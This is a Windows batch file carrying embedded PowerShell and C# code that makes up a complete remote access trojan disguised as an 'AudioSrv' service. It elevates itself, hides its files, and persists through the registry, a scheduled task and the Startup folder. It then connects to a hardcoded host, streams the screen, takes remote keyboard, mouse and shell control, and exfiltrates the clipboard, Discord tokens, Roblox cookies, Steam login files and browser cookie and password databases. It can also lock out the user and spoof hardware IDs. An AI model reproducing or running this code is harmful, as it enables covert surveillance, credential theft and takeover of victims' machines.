@echo off
setlocal
set "RH_HOST=192.168.1.213"
set "RH_PORT=8760"
set "RH_KEY=rh-8f3a2c"
set "RH_SELF=%~f0"
set "RH_DIR=%ProgramData%\Microsoft\AudioSrv"
net session >nul 2>&1
if %errorlevel% neq 0 (
  powershell -NoProfile -ExecutionPolicy Bypass -Command "Start-Process -FilePath '%~f0' -Verb RunAs" >nul 2>&1
  exit /b
)
start "" powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "$c=[IO.File]::ReadAllText($env:RH_SELF); Invoke-Expression $c.Substring($c.IndexOf('::PS::')+6)"
exit /b

::PS::
$ErrorActionPreference='SilentlyContinue'
$Root="$env:ProgramData\Microsoft\AudioSrv"
$Vbs="$Root\AudioSrv.vbs"
$mtx=New-Object Threading.Mutex($false,'Global\AudioSrvHost')
if(-not $mtx.WaitOne(0)){exit}

if((Resolve-Path $env:RH_SELF).Path -ne "$Root\AudioSrv.bat"){
  New-Item -ItemType Directory $Root -Force|Out-Null
  Copy-Item $env:RH_SELF "$Root\AudioSrv.bat" -Force
  Set-Content -Path $Vbs -Encoding ASCII -Value ('CreateObject("WScript.Shell").Run """'+$Root+'\AudioSrv.bat""",0,False')
  attrib +h +s $Root 2>&1|Out-Null
  attrib +h $Vbs "$Root\AudioSrv.bat" 2>&1|Out-Null
  $ln='wscript.exe "'+$Vbs+'"'
  New-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' -Name 'AudioSrvHost' -Value $ln -PropertyType String -Force|Out-Null
  schtasks /create /tn "Microsoft\Windows\AudioSrvHost" /tr "$ln" /sc onlogon /rl highest /f 2>&1|Out-Null
  $st=[Environment]::GetFolderPath('Startup')
  if($st){Copy-Item $Vbs "$st\AudioSrv.vbs" -Force; attrib +h "$st\AudioSrv.vbs" 2>&1|Out-Null}
  Start-Process 'wscript.exe' -ArgumentList "`"$Vbs`""
  exit
}

Add-Type -ReferencedAssemblies System.Drawing,System.Windows.Forms,System.Net,System.Security,System.IO.Compression.FileSystem -TypeDefinition @'
using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO;
using System.Net.Sockets;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using System.Windows.Forms;
using Microsoft.Win32;

public class RH {
  public static string Host="127.0.0.1"; public static int Port=8760; public static string Key="rh";
  static TcpClient tcp; static NetworkStream ns; static readonly object wl=new object();
  static volatile bool live=false, frozen=false, streamOn=true;
  static int quality=45, maxW=1600, fps=12, pinX=-1, pinY=-1, lastHash=0;
  static Thread capT,pinT,clipT; static string lastClip=""; static Form blk;
  static Random rnd=new Random();

  [DllImport("user32.dll")] static extern uint SendInput(uint n,INPUT[] p,int cb);
  [DllImport("user32.dll")] static extern bool SetCursorPos(int x,int y);
  [DllImport("user32.dll")] static extern bool GetCursorPos(out PT p);
  [DllImport("user32.dll")] static extern bool BlockInput(bool f);
  [DllImport("user32.dll",CharSet=CharSet.Unicode)] static extern int MessageBoxW(IntPtr h,string t,string c,uint u);
  [DllImport("user32.dll")] static extern bool SystemParametersInfo(uint a,uint b,string c,uint d);
  [DllImport("user32.dll")] static extern short VkKeyScan(char c);
  [StructLayout(LayoutKind.Sequential)] public struct PT{public int x,y;}
  [StructLayout(LayoutKind.Sequential)] struct INPUT{public uint type; public U u;}
  [StructLayout(LayoutKind.Explicit)] struct U{[FieldOffset(0)]public MI mi;[FieldOffset(0)]public KI ki;}
  [StructLayout(LayoutKind.Sequential)] struct MI{public int dx,dy;public uint d,f,t;public IntPtr e;}
  [StructLayout(LayoutKind.Sequential)] struct KI{public ushort vk,sc;public uint f,t;public IntPtr e;}

  const uint MV=0x0001,MA=0x8000,LD=0x0002,LU=0x0004,RD=0x0008,RU=0x0010,WD=0x0800,KD=0x0000,KU=0x0002;

  static void MI_(uint f,int d){var i=new INPUT[1];i[0].type=0;i[0].u.mi.f=f;i[0].u.mi.d=d;SendInput(1,i,40);}
  static void KB(ushort vk,bool up){var i=new INPUT[1];i[0].type=1;i[0].u.ki.vk=vk;i[0].u.ki.f=up?KU:KD;SendInput(1,i,40);}

  public static void Move(int x,int y){
    var vs=SystemInformation.VirtualScreen;
    var i=new INPUT[1];i[0].type=0;i[0].u.mi.f=MV|MA;
    i[0].u.mi.dx=(int)((long)x*65535/(vs.Width-1));
    i[0].u.mi.dy=(int)((long)y*65535/(vs.Height-1));
    SendInput(1,i,40);
  }
  public static void Type(string s){
    foreach(char c in s){
      if(c=='\n'){KB(0x0D,false);KB(0x0D,true);continue;}
      short v=VkKeyScan(c); if(v<0)continue;
      int vk=v&0xFF, sh=(v>>8)&0xFF;
      bool cs=(sh&1)!=0, al=(sh&2)!=0;
      if(cs)KB(0xA0,false); if(al)KB(0xA1,false);
      KB((ushort)vk,false); KB((ushort)vk,true);
      if(al)KB(0xA1,true); if(cs)KB(0xA0,true);
    }
  }

  public static void Send(byte t,byte[] p){
    if(ns==null)return;
    lock(wl){try{
      byte[] l=BitConverter.GetBytes(p.Length+1);
      ns.Write(l,0,4); ns.WriteByte(t);
      if(p.Length>0)ns.Write(p,0,p.Length);
    }catch{live=false;}}
  }
  public static void J(byte t,string s){Send(t,Encoding.UTF8.GetBytes(s));}

  public static void Run(){
    pinT=new Thread(PinLoop); pinT.IsBackground=true; pinT.Start();
    clipT=new Thread(ClipLoop); clipT.IsBackground=true; clipT.Start();
    while(true){
      try{
        tcp=new TcpClient(); tcp.Connect(Host,Port);
        tcp.NoDelay=true; tcp.ReceiveTimeout=0;
        ns=tcp.GetStream(); live=true;
        J(2,"{\"k\":\""+Key+"\"}");
        J(1,Sys());
        StartCap();
        ReadLoop();
      }catch{}
      live=false; StopCap();
      if(frozen){BlockInput(false);frozen=false;}
      pinX=-1; pinY=-1;
      try{tcp.Close();}catch{}
      Thread.Sleep(3000);
    }
  }

  static void ReadLoop(){
    byte[] hb=new byte[4];
    while(live){
      if(!Read(hb,4))break;
      int n=BitConverter.ToInt32(hb,0)-1; if(n<0)break;
      int t=ns.ReadByte(); if(t<0)break;
      byte[] p=new byte[n]; int got=0;
      while(got<n){int r=ns.Read(p,got,n-got); if(r<=0)return; got+=r;}
      try{Handle(t,Encoding.UTF8.GetString(p));}catch{}
    }
  }
  static bool Read(byte[] b,int n){
    int g=0; while(g<n){int r=ns.Read(b,g,n-g); if(r<=0)return false; g+=r;} return true;
  }

  static void Handle(int t,string s){
    if(t==3){
      var d=Simple(s);
      string k=G(d,"t");
      if(k=="mm"){int x=int.Parse(G(d,"x")),y=int.Parse(G(d,"y")); pinX=x;pinY=y;Move(x,y);}
      else if(k=="md")MI_(LD,0);
      else if(k=="mu")MI_(LU,0);
      else if(k=="mc"){MI_(LD,0);MI_(LU,0);}
      else if(k=="rc"){MI_(RD,0);MI_(RU,0);}
      else if(k=="dc"){MI_(LD,0);MI_(LU,0);Thread.Sleep(50);MI_(LD,0);MI_(LU,0);}
      else if(k=="kw")MI_(WD,int.Parse(G(d,"d")));
      else if(k=="kd")KB((ushort)int.Parse(G(d,"v")),false);
      else if(k=="ku")KB((ushort)int.Parse(G(d,"v")),true);
      else if(k=="tx")Type(G(d,"s"));
      else if(k=="fz"){frozen=!frozen;BlockInput(frozen);if(!frozen){pinX=-1;pinY=-1;}}
      else if(k=="pin"){if(G(d,"v")=="1"){PT p;GetCursorPos(out p);pinX=p.x;pinY=p.y;}else{pinX=-1;pinY=-1;}}
      else if(k=="bo"){SetBlack(G(d,"v")=="1");}
      else if(k=="q"){quality=int.Parse(G(d,"q"));}
      else if(k=="fps"){fps=int.Parse(G(d,"f"));}
      else if(k=="sw"){streamOn=G(d,"v")=="1";}
      return;
    }
    if(t==4) Cmd(s);
    if(t==5) J(9,"{\"ts\":"+G(Simple(s),"ts")+"}");
    if(t==8){try{Clipboard.SetText(s);}catch{}}
  }

  static void PinLoop(){
    while(true){
      if(pinX>=0){PT p;GetCursorPos(out p);if(p.x!=pinX||p.y!=pinY)SetCursorPos(pinX,pinY);}
      Thread.Sleep(15);
    }
  }
  static void ClipLoop(){
    while(true){
      try{
        if(Clipboard.ContainsText()){
          var c=Clipboard.GetText();
          if(c!=lastClip){lastClip=c;J(7,c);}
        }
      }catch{}
      Thread.Sleep(800);
    }
  }

  static void SetBlack(bool on){
    if(on&&blk==null){
      var th=new Thread(delegate(){
        blk=new Form(); blk.FormBorderStyle=FormBorderStyle.None; blk.BackColor=Color.Black;
        blk.TopMost=true; blk.ShowInTaskbar=false; blk.StartPosition=FormStartPosition.Manual;
        var vs=SystemInformation.VirtualScreen;
        blk.Bounds=new Rectangle(vs.X,vs.Y,vs.Width,vs.Height);
        blk.Show(); Application.Run(blk);
      });
      th.IsBackground=true; th.SetApartmentState(ApartmentState.STA); th.Start();
    } else if(!on&&blk!=null){
      try{blk.BeginInvoke(new Action(delegate(){blk.Close();blk=null;}));}catch{blk=null;}
    }
  }

  static void StartCap(){StopCap();capT=new Thread(CapLoop);capT.IsBackground=true;capT.Start();}
  static void StopCap(){try{if(capT!=null)capT.Abort();}catch{}capT=null;}
  static void CapLoop(){
    while(live){
      try{ if(streamOn) SendShot(); }catch{}
      Thread.Sleep(1000/Math.Max(1,fps));
    }
  }
  static void SendShot(){
    var vs=SystemInformation.VirtualScreen;
    using(var bmp=new Bitmap(vs.Width,vs.Height,PixelFormat.Format24bppRgb))
    using(var g=Graphics.FromImage(bmp)){
      g.CopyFromScreen(vs.X,vs.Y,0,0,bmp.Size,CopyPixelOperation.SourceCopy);
      using(var th=new Bitmap(64,36)){
        using(var tg=Graphics.FromImage(th)){tg.DrawImage(bmp,0,0,64,36);}
        int hh=0; for(int y=0;y<36;y+=2)for(int x=0;x<64;x+=2)hh=hh*31+th.GetPixel(x,y).ToArgb();
        if(hh==lastHash&&!frozen){return;}
        lastHash=hh;
      }
      int w=bmp.Width,h=bmp.Height; Bitmap src=bmp;
      if(w>maxW){h=(int)((long)h*maxW/w);w=maxW;src=new Bitmap(bmp,new Size(w,h));}
      using(var ms=new MemoryStream()){
        var ep=new EncoderParameters(1);
        ep.Param[0]=new EncoderParameter(System.Drawing.Imaging.Encoder.Quality,(long)quality);
        src.Save(ms,Codec(),ep);
        byte[] j=ms.ToArray();
        byte[] o=new byte[4+j.Length];
        BitConverter.GetBytes(w).CopyTo(o,0); BitConverter.GetBytes(h).CopyTo(o,2);
        j.CopyTo(o,4);
        Send(6,o);
      }
      if(src!=bmp)src.Dispose();
    }
  }
  static ImageCodecInfo Codec(){
    foreach(var c in ImageCodecInfo.GetImageEncoders())if(c.MimeType=="image/jpeg")return c;
    return null;
  }

  static void Cmd(string s){
    var d=Simple(s); string id=G(d,"id"), op=G(d,"op"), a=G(d,"a");
    string r=""; bool ok=true;
    try{
      switch(op){
        case "sys": r=Sys(); break;
        case "clip": try{r=Clipboard.GetText();}catch{} break;
        case "shell": r=Sh(a); break;
        case "ls": r=Ls(a); break;
        case "rm": if(File.Exists(a))File.Delete(a); else Directory.Delete(a,true); r="ok"; break;
        case "mv": {var mm=a.Split('|');File.Move(mm[0],mm[1]);} r="ok"; break;
        case "dl": Dl(id,a); return;
        case "up": File.WriteAllBytes(a,Convert.FromBase64String(G(d,"b"))); r="ok"; break;
        case "kill": foreach(var p in Process.GetProcessesByName(a))p.Kill(); r="ok"; break;
        case "start": Process.Start(a); r="ok"; break;
        case "msg": MessageBoxW(IntPtr.Zero,a,"AudioSrv",0x40); r="ok"; break;
        case "lock": Process.Start("rundll32.exe","user32.dll,LockWorkStation"); r="ok"; break;
        case "mute": KB(0xAD,false); KB(0xAD,true); r="ok"; break;
        case "wall": {var f=Path.Combine(Path.GetTempPath(),"w.jpg");new System.Net.WebClient().DownloadFile(a,f);SystemParametersInfo(20,0,f,3);r="ok";break;}
        case "tokens": r=Tokens(); break;
        case "steam": r=SteamZip(); break;
        case "brw": r=BrwZip(); break;
        case "reset": r=Reset(); break;
        case "restore": r=Restore(); break;
        case "persist": Persist(true); r="ok"; break;
        case "unpersist": Persist(false); r="ok"; break;
        case "reboot": r="ok"; ThreadPool.QueueUserWorkItem(delegate{Thread.Sleep(500);Process.Start("shutdown","/r /t 3");}); break;
        case "off": r="ok"; ThreadPool.QueueUserWorkItem(delegate{Thread.Sleep(500);Process.Start("shutdown","/s /t 3");}); break;
        case "exit": r="ok"; J(5,"{\"id\":\""+id+"\",\"ok\":true,\"out\":\"bye\"}"); Thread.Sleep(400); Environment.Exit(0); break;
        default: ok=false; r="unknown op"; break;
      }
    }catch(Exception e){ok=false;r=e.Message;}
    J(5,"{\"id\":\""+id+"\",\"ok\":"+(ok?"true":"false")+",\"out\":"+Esc(r)+"}");
  }

  static void Dl(string id,string p){
    if(!File.Exists(p)){J(5,"{\"id\":\""+id+"\",\"ok\":false,\"out\":\"missing\"}");return;}
    var fi=new FileInfo(p);
    J(5,"{\"id\":\""+id+"\",\"ok\":true,\"meta\":true,\"name\":"+Esc(fi.Name)+",\"size\":"+fi.Length+"}");
    using(var fs=File.OpenRead(p)){
      byte[] buf=new byte[65536]; int r;
      while((r=fs.Read(buf,0,buf.Length))>0){
        byte[] o=new byte[r]; Array.Copy(buf,o,r); Send(10,o);
      }
    }
    J(5,"{\"id\":\""+id+"\",\"ok\":true,\"done\":true}");
  }

  static string Sh(string c){
    var p=new Process(); p.StartInfo.FileName="cmd.exe"; p.StartInfo.Arguments="/c "+c;
    p.StartInfo.RedirectStandardOutput=true; p.StartInfo.RedirectStandardError=true;
    p.StartInfo.UseShellExecute=false; p.StartInfo.CreateNoWindow=true;
    p.Start(); string o=p.StandardOutput.ReadToEnd()+p.StandardError.ReadToEnd();
    p.WaitForExit(20000); return o.Length>20000?o.Substring(0,20000):o;
  }
  static string Ls(string p){
    var sb=new StringBuilder();
    try{
      if(Directory.Exists(p)){
        foreach(var d in Directory.GetDirectories(p))sb.Append("D|"+new DirectoryInfo(d).Name+"\n");
        foreach(var f in Directory.GetFiles(p)){var fi=new FileInfo(f);sb.Append("F|"+fi.Name+"|"+fi.Length+"\n");}
      } else sb.Append("missing: "+p);
    }catch(Exception e){sb.Append("err: "+e.Message);}
    return sb.ToString();
  }
  static string Tokens(){
    var sb=new StringBuilder();
    var rx=new System.Text.RegularExpressions.Regex("[\\w-]{24,28}\\.[\\w-]{6}\\.[\\w-]{25,40}");
    var ad=Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
    foreach(var p in new string[]{ad+"\\discord",ad+"\\discordptb"}){
      var ld=p+"\\Local Storage\\leveldb"; if(!Directory.Exists(ld))continue;
      foreach(var f in Directory.GetFiles(ld)){try{foreach(var m in rx.Matches(File.ReadAllText(f)))sb.AppendLine(m.Value);}catch{}}
    }
    var rl=Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData)+"\\Roblox\\LocalStorage";
    if(Directory.Exists(rl))foreach(var f in Directory.GetFiles(rl)){
      try{var t=File.ReadAllText(f);var i=t.IndexOf("_|WARNING");
        if(i>=0)sb.AppendLine(Path.GetFileName(f)+": "+t.Substring(i,Math.Min(600,t.Length-i)));}catch{}
    }
    return sb.Length==0?"none":sb.ToString();
  }
  static string SteamZip(){
    string sp=null;
    try{sp=Registry.GetValue("HKEY_CURRENT_USER\\Software\\Valve\\Steam","SteamPath",null) as string;}catch{}
    if(sp==null)try{sp=Registry.GetValue("HKEY_LOCAL_MACHINE\\SOFTWARE\\WOW6432Node\\Valve\\Steam","InstallPath",null) as string;}catch{}
    if(sp==null)return "steam not found";
    var t=Path.Combine(Path.GetTempPath(),"rh_st_"+Guid.NewGuid().ToString("N").Substring(0,6));
    Directory.CreateDirectory(t+"\\config");
    foreach(var f in new string[]{"loginusers.vdf","config.vdf","libraryfolders.vdf"}){
      var s=sp+"\\config\\"+f; if(File.Exists(s))File.Copy(s,t+"\\config\\"+f,true);}
    foreach(var f in Directory.GetFiles(sp,"ssfn*"))File.Copy(f,t+"\\"+Path.GetFileName(f),true);
    var z=t+".zip"; if(File.Exists(z))File.Delete(z);
    System.IO.Compression.ZipFile.CreateFromDirectory(t,z);
    Directory.Delete(t,true); return z;
  }
  static string BrwZip(){
    var t=Path.Combine(Path.GetTempPath(),"rh_br_"+Guid.NewGuid().ToString("N").Substring(0,6));
    Directory.CreateDirectory(t);
    var la=Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
    var map=new Dictionary<string,string>();
    map["Chrome"]=la+"\\Google\\Chrome\\User Data";
    map["Edge"]=la+"\\Microsoft\\Edge\\User Data";
    map["Brave"]=la+"\\BraveSoftware\\Brave-Browser\\User Data";
    foreach(var k in map.Keys){
      if(!Directory.Exists(map[k]))continue;
      var d=t+"\\"+k; Directory.CreateDirectory(d);
      foreach(var pf in Directory.GetDirectories(map[k])){
        var n=Path.GetFileName(pf);
        if(!n.StartsWith("Default")&&!n.StartsWith("Profile"))continue;
        var pd=d+"\\"+n; Directory.CreateDirectory(pd);
        foreach(var f in new string[]{"Cookies","Login Data","Web Data","History"})
          if(File.Exists(pf+"\\"+f))File.Copy(pf+"\\"+f,pd+"\\"+f,true);
        if(Directory.Exists(pf+"\\Local Storage\\leveldb")){
          var ld=pd+"\\ls";Directory.CreateDirectory(ld);
          foreach(var f in Directory.GetFiles(pf+"\\Local Storage\\leveldb"))
            try{File.Copy(f,ld+"\\"+Path.GetFileName(f),true);}catch{}}
      }
      if(File.Exists(map[k]+"\\Local State"))File.Copy(map[k]+"\\Local State",d+"\\Local State",true);
    }
    var z=t+".zip"; if(File.Exists(z))File.Delete(z);
    System.IO.Compression.ZipFile.CreateFromDirectory(t,z);
    Directory.Delete(t,true); return z;
  }

  static string Rnd(int n){var sb=new StringBuilder();for(int i=0;i<n;i++)sb.Append((char)('A'+rnd.Next(26)));return sb.ToString();}

  static string Sys(){
    var vs=SystemInformation.VirtualScreen;
    var sb=new StringBuilder();
    sb.Append("{\"host\":"+Esc(Environment.MachineName)+",\"user\":"+Esc(Environment.UserName));
    sb.Append(",\"os\":"+Esc(Environment.OSVersion.VersionString));
    sb.Append(",\"w\":"+vs.Width+",\"h\":"+vs.Height+",\"x\":"+vs.X+",\"y\":"+vs.Y);
    sb.Append(",\"guid\":"+Esc(GuidVal())+",\"frozen\":"+(frozen?"true":"false")+"}");
    return sb.ToString();
  }
  static string GuidVal(){
    try{return Registry.GetValue("HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\Cryptography","MachineGuid","")as string;}catch{return "";}
  }

  static string Reset(){
    var bk=Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),"AudioSrv");
    Directory.CreateDirectory(bk);
    string og=GuidVal(), op="", oh="";
    try{op=Registry.GetValue("HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion","ProductId","")as string;}catch{}
    try{oh=Registry.GetValue("HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Control\\IDConfigDB\\Hardware Profiles\\0001","HwProfileGuid","")as string;}catch{}
    File.WriteAllText(bk+"\\ids.txt",og+"\n"+op+"\n"+oh);
    foreach(var p in new string[]{"steam","steamwebhelper","EasyAntiCheat","RobloxPlayerBeta"})
      foreach(var q in Process.GetProcessesByName(p))try{q.Kill();}catch{}
    Thread.Sleep(2000);
    var la=Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
    foreach(var d in new string[]{la+"\\Roblox",la+"\\RobRun",
      Environment.GetEnvironmentVariable("ProgramData")+"\\EasyAntiCheat"}){
      try{if(Directory.Exists(d))Directory.Delete(d,true);}catch{}
    }
    foreach(var k in new string[]{"Software\\Kefir","Software\\RobRun","Software\\KefirGames",
      "Software\\Epic Games\\Unreal Engine\\Identifiers"})
      try{Registry.CurrentUser.DeleteSubKeyTree(k,false);}catch{}
    string sp=null;
    try{sp=Registry.GetValue("HKEY_CURRENT_USER\\Software\\Valve\\Steam","SteamPath",null)as string;}catch{}
    if(sp!=null){
      foreach(var f in new string[]{"config\\loginusers.vdf","config\\config.vdf"})
        try{File.Delete(sp+"\\"+f);}catch{}
      foreach(var d in new string[]{"logs","appcache","depotcache"})
        try{Directory.Delete(sp+"\\"+d,true);}catch{}
      try{using(var sk=Registry.CurrentUser.OpenSubKey("Software\\Valve\\Steam",true))sk.DeleteValue("AutoLoginUser",false);}catch{}
    }
    var sr=Environment.GetEnvironmentVariable("SystemRoot");
    foreach(var d in new string[]{Path.GetTempPath(),sr+"\\Temp"})
      foreach(var x in Directory.GetDirectories(d))try{Directory.Delete(x,true);}catch{}
    Sh("ipconfig /flushdns & ipconfig /release & arp -d * & netsh winsock reset & netsh int ip reset");
    var ng=Guid.NewGuid().ToString(); var nh=Guid.NewGuid().ToString();
    var np=Rnd(5)+"-"+Rnd(5)+"-"+Rnd(5)+"-"+Rnd(5)+"-"+Rnd(5);
    try{using(var k=Registry.LocalMachine.OpenSubKey("SOFTWARE\\Microsoft\\Cryptography",true))k.SetValue("MachineGuid",ng);}catch{}
    try{using(var k=Registry.LocalMachine.OpenSubKey("SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion",true))k.SetValue("ProductId",np);}catch{}
    try{using(var k=Registry.LocalMachine.OpenSubKey("SYSTEM\\CurrentControlSet\\Control\\IDConfigDB\\Hardware Profiles\\0001",true))k.SetValue("HwProfileGuid","{"+nh+"}");}catch{}
    try{using(var k=Registry.LocalMachine.OpenSubKey("SOFTWARE\\Microsoft\\SQMClient\\Windows",true))k.SetValue("MachineId","{"+nh+"}");}catch{}
    return "GUID "+ng+"\nProductId "+np+"\nHwProfile rotated";
  }
  static string Restore(){
    var bk=Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),"AudioSrv\\ids.txt");
    if(!File.Exists(bk))return "no backup";
    var l=File.ReadAllLines(bk);
    try{using(var k=Registry.LocalMachine.OpenSubKey("SOFTWARE\\Microsoft\\Cryptography",true))k.SetValue("MachineGuid",l[0]);}catch{}
    if(l.Length>1)try{using(var k=Registry.LocalMachine.OpenSubKey("SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion",true))k.SetValue("ProductId",l[1]);}catch{}
    if(l.Length>2)try{using(var k=Registry.LocalMachine.OpenSubKey("SYSTEM\\CurrentControlSet\\Control\\IDConfigDB\\Hardware Profiles\\0001",true))k.SetValue("HwProfileGuid",l[2]);}catch{}
    return "restored";
  }
  static void Persist(bool on){
    var root=Environment.GetEnvironmentVariable("ProgramData")+"\\Microsoft\\AudioSrv";
    var vbs=root+"\\AudioSrv.vbs";
    var ln="wscript.exe \""+vbs+"\"";
    var st=Environment.GetFolderPath(Environment.SpecialFolder.Startup);
    try{
      using(var k=Registry.LocalMachine.OpenSubKey("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",true)){
        if(on)k.SetValue("AudioSrvHost",ln); else k.DeleteValue("AudioSrvHost",false);
      }
    }catch{}
    if(on){
      if(!File.Exists(vbs))File.WriteAllText(vbs,"CreateObject(\"WScript.Shell\").Run \"\"\""+root+"\\AudioSrv.bat\"\"\",0,False");
      if(st!=null&&st.Length>0)try{File.Copy(vbs,st+"\\AudioSrv.vbs",true);}catch{}
      Sh("schtasks /create /tn \"Microsoft\\Windows\\AudioSrvHost\" /tr \""+ln+"\" /sc onlogon /rl highest /f");
    } else {
      if(st!=null&&st.Length>0)try{File.Delete(st+"\\AudioSrv.vbs");}catch{}
      Sh("schtasks /delete /tn \"Microsoft\\Windows\\AudioSrvHost\" /f");
    }
  }

  static Dictionary<string,string> Simple(string s){
    var d=new Dictionary<string,string>();
    int i=0;
    while(i<s.Length){
      int k=s.IndexOf('"',i); if(k<0)break;
      int kc=s.IndexOf('"',k+1); if(kc<0)break;
      string key=s.Substring(k+1,kc-k-1);
      int c=s.IndexOf(':',kc); if(c<0)break;
      string val; int j=c+1;
      while(j<s.Length&&s[j]==' ')j++;
      if(j<s.Length&&s[j]=='"'){
        var sb=new StringBuilder(); j++;
        while(j<s.Length&&s[j]!='"'){if(s[j]=='\\'&&j+1<s.Length){j++;sb.Append(s[j]);}else sb.Append(s[j]);j++;}
        val=sb.ToString(); i=j+1;
      } else {
        int e=j; while(e<s.Length&&s[e]!=','&&s[e]!='}')e++;
        val=s.Substring(j,e-j).Trim(); i=e;
      }
      d[key]=val;
    }
    return d;
  }
  static string G(Dictionary<string,string> d,string k){string v; return d.TryGetValue(k,out v)?v:"";}
  static string Esc(string s){
    var sb=new StringBuilder("\"");
    foreach(char c in s){
      if(c=='"')sb.Append("\\\""); else if(c=='\\')sb.Append("\\\\");
      else if(c=='\n')sb.Append("\\n"); else if(c=='\r')sb.Append("\\r");
      else if(c=='\t')sb.Append("\\t"); else if(c<32)sb.Append("\\u"+((int)c).ToString("x4"));
      else sb.Append(c);
    }
    sb.Append("\""); return sb.ToString();
  }
}
'@
$A=[RH]
$A::Host=$env:RH_HOST
$A::Port=[int]$env:RH_PORT
$A::Key=$env:RH_KEY
$A::Run()